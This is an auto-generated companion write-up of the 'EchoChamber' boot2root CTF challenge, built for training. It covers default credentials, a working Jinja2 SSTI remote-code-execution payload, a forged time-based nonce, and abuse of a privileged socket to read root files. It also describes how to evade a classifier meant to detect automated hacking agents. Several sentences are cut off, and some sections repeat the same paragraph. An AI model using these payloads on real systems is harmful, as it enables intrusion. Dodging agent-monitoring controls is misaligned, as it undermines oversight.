# EchoChamber

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-19C153DC5E5CC140`
> Repository: hax1ng/Cryovault-2026-Quals
> Original path: boot2root/echochamber/README.md
> Source: https://github.com/hax1ng/Cryovault-2026-Quals/blob/f93878a9e631c8fa68c5a49d1e1add381aec4b5b/boot2root/echochamber/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Deploy the box: https://tryhackme.com/jr/cryovault20263 — Flag format: isfcr{...} A boot2root where the box *watches how you type*. If a behavioural classifier decides your session looks like an automated hacking agent, a root-owned "warden" service silently swaps key files (including the flags) for decoys. The trick isn't a new exploit for root — it's realising the box is gaslighting you and using its own published mechanisms to get the real view. Authorized, disposable TryHackMe room; target IP changes per deploy. Uses as a placeholder.

## Concept

Reproduce the documented solution for EchoChamber and recover the flag.

## Objective

Reproduce the documented solution for EchoChamber and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 4/4 snippets parsed; none executed.

## Indicators

- Initial Analysis
- Vulnerability / Core Concept
- Vulnerability / Core Concept (command 2)
- Vulnerability / Core Concept (command 3)

## Tools

nmap, python, strings, file

## Phases

### analysis: Initial Analysis

nmap -sC -sV -p22,80 showed SSH and an nginx-fronted web app ("Anadyne Alert Review Console"). The login page openly advertises dev credentials: After login the dashboard is unusually chatty about its own internals — this is the challenge warning you: classifier source at /opt/echochamber/classifier.py; verdicts written to /var/log/echo/verdicts.jsonl; a warden that swaps symlinks when a session "looks automated"; terminal input monitored via a preloaded libechotap.so. In other words: blindly pa

**Expected:** analyst : analyst

### analysis: Vulnerability / Core Concept

1. Jinja2 SSTI. POST /api/alert/preview concatenates title and body into a string passed to render_template_string(). {"title":"{{7*7}}"} previews 49. Escalate to RCE: Runs as uid=1001(analyst). See exploit.py — it base64-wraps the command so quotes/metacharacters never touch the Jinja expression. 2. The echo chamber (why files are fake). Spawned shells preload libechotap.so, which logs input; classifier.py scores the session on known tool strings (linpeas.sh, typical nmap, reverse-shell snippet

Documented artifact:
analyst:analyst login
  -> Jinja2 SSTI in /api/alert/preview  -> RCE as analyst
  -> read classifier/warden source, understand the decoy swap
  -> let the "agent" verdict go stale, freeze the warden in HUMAN mode
  -> forge sentinel's time-based nonce
  -> sentinel runs our command with CAP_DAC_READ_SEARCH -> reads the real flags

**Expected:** {{cycler.__init__.__globals__.os.popen('id').read()}}

### analysis: Vulnerability / Core Concept (command 2)

1. Jinja2 SSTI. POST /api/alert/preview concatenates title and body into a string passed to render_template_string(). {"title":"{{7*7}}"} previews 49. Escalate to RCE: Runs as uid=1001(analyst). See exploit.py — it base64-wraps the command so quotes/metacharacters never touch the Jinja expression. 2. The echo chamber (why files are fake). Spawned shells preload libechotap.so, which logs input; classifier.py scores the session on known tool strings (linpeas.sh, typical nmap, reverse-shell snippet

```bash
/home/sentinel/user.txt   /root/root.txt
/etc/sentinel/dispatch.json   /etc/sentinel/suid.conf
```

**Expected:** {{cycler.__init__.__globals__.os.popen('id').read()}}

### analysis: Vulnerability / Core Concept (command 3)

1. Jinja2 SSTI. POST /api/alert/preview concatenates title and body into a string passed to render_template_string(). {"title":"{{7*7}}"} previews 49. Escalate to RCE: Runs as uid=1001(analyst). See exploit.py — it base64-wraps the command so quotes/metacharacters never touch the Jinja expression. 2. The echo chamber (why files are fake). Spawned shells preload libechotap.so, which logs input; classifier.py scores the session on known tool strings (linpeas.sh, typical nmap, reverse-shell snippet

```python
nonce = sha256(f"{int(time.time())//60}:sentinel-salt-v1-a3b7c2d9").hexdigest()[:16]
```

**Expected:** {{cycler.__init__.__globals__.os.popen('id').read()}}

### exploitation: Exploitation

Get the environment into HUMAN mode and frozen, using a single non-fingerprinted command through the SSTI: Stage the sentinel client (sentinel_client.py, included) and talk to the socket during the pause window. It computes the minute nonce, base64-encodes the payload, and asks sentinel to run it: Sentinel executes /bin/sh -c as sentinel, the child keeps CAP_DAC_READ_SEARCH, and the JSON reply carries the real flag in stdout.

```bash
./exploit.py 'sleep 25; printf pause > /opt/echochamber/pause; sleep 2; cat /var/lib/warden/warden.state'
# verify the targets resolve under real/, not decoy/:
./exploit.py 'readlink -f /root/root.txt; readlink -f /etc/sentinel/dispatch.json'
```

### exploitation: Exploitation (command 2)

Get the environment into HUMAN mode and frozen, using a single non-fingerprinted command through the SSTI: Stage the sentinel client (sentinel_client.py, included) and talk to the socket during the pause window. It computes the minute nonce, base64-encodes the payload, and asks sentinel to run it: Sentinel executes /bin/sh -c as sentinel, the child keeps CAP_DAC_READ_SEARCH, and the JSON reply carries the real flag in stdout.

```bash
B64=$(base64 -w0 sentinel_client.py)
./exploit.py "echo $B64 | base64 -d > /tmp/sentinel_client.py"

# user flag:
./exploit.py "python3 /tmp/sentinel_client.py 'cat /home/sentinel/user.txt'"
# root flag:
./exploit.py "python3 /tmp/sentinel_client.py 'cat /root/root.txt'"
```

### flag_recovery: Flag

The root flag *is* the lesson: if ordinary enumeration is what the box detects, stop playing that game and study the mechanism changing your environment.

Documented artifact:
   # user
   # root

## Lessons Learned

- A world-writable "pause" control over a root security service is itself the
- A 0666 Unix socket is not an authorization boundary, and a nonce derived
- CAP_DAC_READ_SEARCH bypasses file-read DAC — never let it reach an arbitrary
- Deception/decoys slow an attacker but don't fix the SSTI, default creds, or

## Source

- Repository: `hax1ng/Cryovault-2026-Quals`
- Path: `boot2root/echochamber/README.md`
- Commit: `f93878a9e631c8fa68c5a49d1e1add381aec4b5b`
- URL: https://github.com/hax1ng/Cryovault-2026-Quals/blob/f93878a9e631c8fa68c5a49d1e1add381aec4b5b/boot2root/echochamber/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
